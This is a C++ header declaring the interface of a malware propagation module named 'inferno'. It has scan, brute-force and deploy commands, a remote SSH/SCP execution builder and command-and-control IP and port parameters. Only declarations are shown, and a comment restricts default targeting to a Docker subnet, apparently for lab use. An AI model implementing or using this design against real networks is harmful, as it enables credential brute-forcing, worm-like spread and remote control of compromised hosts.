#pragma once

#include <cstdint>
#include <string>
#include <vector>

namespace inferno {

class Propagator {
public:
    Propagator() = default;
    ~Propagator() = default;
    Propagator(const Propagator&) = delete;
    Propagator& operator=(const Propagator&) = delete;

    struct Result {
        bool success;
        std::string output;
    };

    enum class Command : uint8_t {
        SCAN  = 0,
        BRUTE = 1,
        DEPLOY = 2
    };

    Result execute(Command cmd, const std::string& target,
                   const std::string& c2_ip, uint16_t c2_port);

private:
    Result scan();
    Result brute(const std::string& target);
    Result deploy(const std::string& target,
                  const std::string& c2_ip, uint16_t c2_port);

#ifdef INFERNO_TESTING
public:
#endif
    // Pure string builder — unit-testable without spawning SSH/SCP.
    static std::string buildRemoteExecCmd(const std::string& user,
                                          const std::string& pass,
                                          const std::string& target,
                                          const std::string& remote_path,
                                          const std::string& c2_ip,
                                          uint16_t c2_port);

    // Only target Docker bridge subnet by default for safety
    static constexpr const char* DEFAULT_SUBNET = "172.17.0.0/16";
};

} // namespace inferno
